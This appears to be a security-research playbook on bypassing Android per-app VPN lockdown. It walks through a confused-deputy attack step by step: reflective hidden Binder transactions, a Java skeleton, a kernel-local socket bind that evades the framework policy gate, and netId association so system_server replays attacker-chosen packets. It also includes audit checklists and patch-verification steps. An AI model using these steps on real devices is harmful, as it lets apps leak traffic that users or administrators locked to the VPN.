# Android VPN Bypass — Field Playbook

Hidden Binder APIs, confused-deputy replay, and VPN-lockdown bypass in Android system services.

**Core triage pattern:** untrusted app → Binder registration of attacker-controlled state → privileged system component later replays that state under system identity.

---

## Binder Transaction Surface Triage

**When to use:** You hold an app or a system image and want to enumerate every Binder entry point that a normal SDK hides, before attempting any network-bypass work.

**Preconditions:** Rooted device or emulator with the target build pulled; `jadx`/`apktool`/`baksmali` installed; build fingerprint identified (`getprop ro.build.fingerprint`).

**Actions:**

1. Identify the exact framework version under test. Treat all transaction numbers and method layouts as build-specific.
   ```
   getprop ro.build.fingerprint
   getprop ro.build.version.release
   getprop ro.build.version.sdk
   adb shell getprop | grep -iE 'ro.(build|product|vendor)'
   ```
2. Pull the platform artifacts for that build: `framework.jar`, `framework-res`, APEX jars, and vendor service jars.
   ```
   adb pull /system/framework/framework.jar
   adb pull /apex/com.android.tethering.apex
   find / -name 'framework*.jar' -o -name '*service*.jar' 2>/dev/null | head -50
   ```
3. Decompile each artifact and keep the smali/Java of the `Stub` classes.
   ```
   jadx -d out_framework framework.jar
   apktool d framework-res.apk -o out_res
   ```
4. Map `Stub.onTransact()` case numbers to method names and parameter types.
   ```
   rg -n 'onTransact|case [0-9]+:' out_framework/sources/android/os/ -g '*.java'
   rg -n 'writeInterfaceToken|readTypedObject|readByteArray|readStrongBinder' out_framework/sources/android/net/
   ```
5. Rank transactions by risk using the shape `network object + raw bytes + delayed execution`.
6. Record each candidate's transaction code, interface token string, and argument layout into a working table for the reproduce stage.

**Risk table:**

| Signal | Why it matters |
|---|---|
| `ParcelFileDescriptor` / socket-like object accepted | Attacker supplies the handle, service owns the privileges |
| `byte[]` payload treated as protocol data | No type validation → confused deputy |
| No `@EnforcePermission` | Any app may call it |
| No `enforceCallingOrSelfPermission()` / `checkCallingPermission()` | Caller identity unchecked |
| No UID allowlist | No per-app policy gate |
| No SELinux restriction | Sandbox does not compensate |
| Privileged side recreates socket later | Replay under `system_server` / `system` UID (1000) |
| Network chosen from saved metadata | Attacker steers egress |

---

## Hidden API Reachability via Reflection

**When to use:** The SDK method is `@hide` or the AIDL is not in the public SDK, but the underlying Binder service is still registered and reachable.

**Preconditions:** The service name string must exist in the running build's service registry (`service list | grep connectivity`). Target app must hold whatever the path really requires — hidden API enforcement must be off (`settings put global hidden_api_policy 1`, debuggable app, or reflection on a `hiddenapi` bypass).

**Actions:**

1. Confirm the service is registered on-device.
   ```
   adb shell service list | grep -iE 'connectivity|network|traffic'
   ```
2. Confirm the interface token string in the decompiled AIDL stub — copy it exactly.
   ```
   rg -n 'android.net.IConnectivityManager|DESCRIPTOR' out_framework/sources/android/net/IConnectivityManager.java
   ```
3. From the app, resolve the `IBinder` reflectively and transact directly.
4. Verify the transaction code against the decompiled `Stub.TRANSACTION_*` constant for *this* build — do not reuse a constant from another release.
5. Register the state, then confirm with a packet capture.

**Minimal direct-transaction skeleton (app-side Java):**

```java
IBinder svc = (IBinder) Class.forName("android.os.ServiceManager")
    .getMethod("getService", String.class).invoke(null, "connectivity");
Parcel data = Parcel.obtain();
try {
    data.writeInterfaceToken("android.net.IConnectivityManager");
    data.writeTypedObject(pfd, 0);
    data.writeByteArray(payload);
    svc.transact(TXN_REGISTER, data, null, IBinder.FLAG_ONEWAY);
} finally {
    data.recycle();
}
```

**Actions (continued):**

6. Place the call in a `try/catch` around `transact()`; a `SecurityException` here means a permission check *does* exist — switch to the audit path, not the exploit path.
7. If `FLAG_ONEWAY` is rejected, re-read the stub: a synchronous reply may be required, and the reply parcel must be read to avoid a leaked parcel.

---

## Kernel-Local Bind vs Policy-Aware Bind

**When to use:** A per-app VPN lockdown is enforced, but you need to reach the physical network — or you need to determine whether a socket's association was ever policy-checked.

**Preconditions:** VPN active with lockdown enforced (always-on VPN + block connections without VPN). App holds `INTERNET`; `Network.bindSocket()` requires an available `Network` handle from `ConnectivityManager`.

**Actions:**

1. Enumerate visible networks and their link properties from the app.
   ```
   ConnectivityManager.getAllNetworks()
   ConnectivityManager.getLinkProperties(netId)
   ```
2. Try the policy-aware path first and record the failure — this is your control case.
   ```
   Network.bindSocket(datagramSocket)
   ```
3. Compare with the kernel-local path, which reaches the `bind()` syscall and only checks whether the local IP exists on an interface.
   ```
   new DatagramSocket(new InetSocketAddress(<local-ip>, 0))
   ```
4. State the difference explicitly in your notes: the syscall-level path shapes metadata without passing the higher-level VPN policy gate, because the gate lives in the framework wrapper, not the kernel.
5. Re-test the same operation after re-establishing the VPN to confirm the lockdown comparison holds.

**Path comparison table:**

| Path | Framework policy gate | Kernel check |
|---|---|---|
| `Network.bindSocket()` | Yes (VPN lockdown enforced) | — |
| `new DatagramSocket(addr)` → `bind()` | No | Local IP exists on an interface |
| `Socket.connect()` on rebound socket | No | Route lookup only |

---

## UDP Connect for netId / SO_MARK Association

**When to use:** The socket must be associated with the physical network's `netId` (or carry a `SO_MARK`) so that a later privileged replay lands on the real interface instead of the tunnel.

**Preconditions:** App has `INTERNET`; the target physical network's `netId` is known from `getAllNetworks()` / `LinkProperties`.

**Actions:**

1. Resolve the physical network handle and its `netId` from `ConnectivityManager`.
2. Create the socket with the kernel-local bind (previous technique).
3. Issue the UDP `connect()` — it transmits no traffic, but it associates the socket with the physical network `netId` / `SO_MARK`.
4. Inspect the resulting socket state to confirm the association before handing it to the Binder call.
   ```
   adb shell cat /proc/net/udp | head -20
   adb shell ss -uanp
   ```
5. Pass the connected socket plus attacker-controlled bytes to the Binder method in the argument layout you verified in the triage step.

**Note for the report:** the `connect()` step is a metadata operation, not a transmission step. Say so; do not claim it sent traffic.

---

## Delayed Privileged Replay (Confused Deputy)

**When to use:** You have a working Binder registration and need to prove that a privileged component later acts on the attacker-controlled state.

**Preconditions:** A privileged service in `system_server` consumes the registered state. Packet capture available on the device.

**Actions:**

1. Register the attacker-controlled state through the Binder entry point.
2. Kill the app and its process to eliminate any client-side effect:
   ```
   adb shell am force-stop <package>
   adb shell ps -A | grep <package>
   ```
3. Start a capture on the physical interface (not the tunnel) and watch for a later packet carrying your payload.
   ```
   adb shell tcpdump -i any -nn -s0 -w /sdcard/replay.pcap 'udp port <dport>'
   adb pull /sdcard/replay.pcap
   ```
4. Attribute the delayed packet to the privileged UID, not the app UID:
   ```
   adb shell dumpsys connectivity | grep -A5 'NetworkAgentInfo'
   adb shell dumpsys netstats detail | grep -iE 'uid=1000|iface='
   ```
5. Record the delay between registration and replay — delayed execution is the strongest single indicator of a confused deputy.
6. Repeat with a distinct payload per run to prove the bytes are attacker-chosen, not synthesized by the service.

**Attribution table:**

| Signal | Wrong conclusion | Right conclusion |
|---|---|---|
| Packet arrives after app process died | App sent it | Privileged service replayed it |
| Packet source UID is 1000 (`system`) | App owns UID 1000 | Deputy replayed under system identity |
| Payload matches registered bytes byte-for-byte | Coincidence | Direct replay of attacker state |

**Root-cause statement to record:** per-app VPN policy is enforced against the *original app UID*. A privileged deputy replaying traffic is not evaluated by that policy, so the lockdown never fires.

---

## Payload Format Validation Audit

**When to use:** You are reviewing a service method that accepts raw bytes and need to state precisely what validation is missing.

**Preconditions:** Decompiled privileged service source or smali for the consuming method.

**Actions:**

1. Locate the byte-consuming branch and trace whether the payload is parsed or passed through.
   ```
   rg -n 'readByteArray|byte\[\]|ByteBuffer' out_framework/sources/android/net/ -g '*.java'
   ```
2. Check for a frame/format check: magic, version, length field, type tag, checksum.
3. Determine whether the bytes are interpreted as protocol data (e.g. a QUIC frame) or as an opaque payload.
4. Check whether the reconstructed socket matches the declared protocol, or whether any socket may carry any bytes.
5. Write the finding as: missing validation at *function*, expected check, observed behaviour.

**Audit checklist:**

| Check | Present? |
|---|---|
| Magic / frame type tag verified | |
| Declared length within bounds | |
| Version field checked | |
| Payload length matches declared length | |
| Socket type consistent with claimed protocol | |
| Caller identity re-verified at use time | |
| Original caller UID re-checked before replay | |
| Original caller network policy re-checked before replay | |

---

## Remediation Verification

**When to use:** After a platform update or a service patch, to confirm the bypass is actually closed.

**Preconditions:** Patched build with a different `ro.build.fingerprint`; same test harness.

**Actions:**

1. Re-run the Binder transaction triage on the patched build and locate the changed method.
2. Confirm the fix type: caller permission enforced, UID allowlist added, payload format validated, or the flow removed.
3. Re-run the hidden-API reflection call and expect a `SecurityException` or a stricter reply.
4. Re-run the delayed replay test and expect no packet on the physical interface.
5. Compare transaction codes and layouts between builds — they shift between releases, so re-derive rather than reuse.

**Remediation mapping table:**

| Fix layer | What it addresses | Sufficient alone? |
|---|---|---|
| Platform update to system service | The system-service flaw | Yes — primary remediation |
| `@EnforcePermission` on the method | Unauthorized callers | Yes for that entry point |
| Payload format validation | Type-confusion replay | Yes for that path |
| Caller UID re-check before replay | Confused deputy | Yes, if re-checked against original UID |
| App-layer VPN change | — | No — cannot reliably patch a confused deputy in `system_server` |

---

## Operator Notes

- Confirm every transaction code against the target framework build. A constant copied from another release is a wasted run.
- Always run the policy-aware control case (`Network.bindSocket()`) before the kernel-local case, so the report shows the contrast.
- A packet that appears after the app process is dead is the decisive artifact; capture it, pull it, and keep it.
- Keep a per-run unique payload so replay is provably attacker-controlled.
- Review conclusions about *policy* (what should have blocked the flow) separately from *reachability* (what the code actually does). Confusing the two is the most common source of incorrect findings.
- An application-layer VPN cannot compensate for a confused deputy in `system_server`; record that when scoping remediation for an app vendor.
